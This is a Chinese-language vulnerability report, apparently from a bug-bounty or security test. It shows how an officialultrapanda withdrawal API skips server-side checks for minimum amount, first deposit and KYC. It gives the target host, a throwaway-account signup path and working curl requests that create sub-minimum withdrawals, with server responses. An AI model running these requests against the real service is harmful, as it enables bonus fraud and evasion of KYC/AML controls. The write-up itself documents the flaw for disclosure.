# officialultrapanda 提现业务规则绕过（最小金额/首充前置/KYC 服务端未校验）

目标：https://api.officialultrapanda.com
入口：POST /api/v1/withdraw

## 0. 前置条件

- 一个自助注册的普通玩家账号：mail.tm 临时邮箱 → POST /api/v1/auth/send-verification-code → POST /api/v1/auth/register（无 captcha、无手机号）
- 账号只有注册赠送余额（本环境 $2），从未充值、无 KYC
- 登录返回的 JWT：`Authorization: Bearer <JWT>`

## 1. 先取证：读取平台对外声明的规则与通道配置

### 1.1 通道配置（最低提现额 + 是否自动放款）

```http
GET /api/v1/withdraw-methods HTTP/1.1
Host: api.officialultrapanda.com
Authorization: Bearer <JWT>
```

```json
{"data":[
  {"name":"cash_app","minAmount":50,"min_amount":50,"maxAmount":0,"automated":true},
  {"name":"chime","min_amount":50}
]}
```

判据：通道自身声明 `min_amount=50`，且 `automated=true`（自动放款通道）。

### 1.2 平台提现规则文案

```http
GET /api/v1/site-settings/cashout-rules HTTP/1.1
Host: api.officialultrapanda.com
```

返回 content 中明文包含：

1. Minimum withdrawal amount is $50.
2. ...
3. ...
4. You must have completed at least one deposit before withdrawing.
5. ...
6. ...
7. Account must be verified with valid identification documents.

### 1.3 证明账号不满足首充前置

```http
GET /api/v1/deposit HTTP/1.1
Host: api.officialultrapanda.com
Authorization: Bearer <JWT>
```

```json
{"data":{"deposits":[],"summary":{"completedCount":0,"totalDeposits":0}}}
```

判据：`totalDeposits=0` ⇒ 从未充值；无任何 KYC 记录。

## 2. 利用：创建低于下限的 pending 提现单

```bash
# $1 < $50；账号未充值/未 KYC
curl -s -X POST 'https://api.officialultrapanda.com/api/v1/withdraw' \
  -H "Authorization: Bearer $JWT" \
  -H 'Content-Type: application/json' \
  -d '{"amount":1,"methodId":"<METHOD_ID>","payoutFields":{"cashtag":"$artextest"}}'
```

响应 200：

```json
{"success":true,"message":"Withdraw request created successfully",
 "data":{"withdraw":{"withdraw_id":"UPO-JTQZJMgFCg8k7FdFVAK2A",
                     "amount":1,"status":"pending","fulfillment":"pending"},
         "balance":1}}
```

压到 0.01 同样成功（连续 4 笔）：

```bash
curl -s -X POST 'https://api.officialultrapanda.com/api/v1/withdraw' \
  -H "Authorization: Bearer $JWT" -H 'Content-Type: application/json' \
  -d '{"amount":0.01,"methodId":"<METHOD_ID>","tipAmount":0,"payoutFields":{"cashtag":"$artextest"}}'
# 200 → withdraw_id=UPO-pYKpw9b-GuB5X9hDgwGyZ, amount=0.01, status=pending
```

缺失 `payoutFields`（无收款账户）也能创建成功。

回读台账：

```http
GET /api/v1/withdrawals/me HTTP/1.1
Authorization: Bearer <JWT>
```

## 3. 阴性对照（证明 200 不是响应伪造）

```bash
# 余额仅 1 时请求 2
POST {"amount":2,"methodId":"<METHOD_ID>","payoutFields":{...}}  → 400 {"success":false,"message":"Insufficient balance"}
# 负数
POST {"amount":-50,...}                                          → 400 amount must be greater than 0
```

结论：服务端只实现 `amount > 0` 与余额充足两项判断；
`min_amount=50`、首充前置、KYC/AML、提现/充值方式匹配四项业务规则全部缺失。

## 4. 影响与边界

- 可绕过最低提现门槛、首充前置与 KYC/AML 流程，把注册赠金直接转成可下发的 pending 提现单；
  通道 `automated=true` 时存在被自动放款风险；邮箱可批量注册放大。
- 本次实测 `payoutFields.cashtag` 指向不存在的 `$artextest`，只验证到 **可创建 pending 提现单**，
  **未验证真实资金下发/到账**。评估时须区分"可建单"与"已到账"。
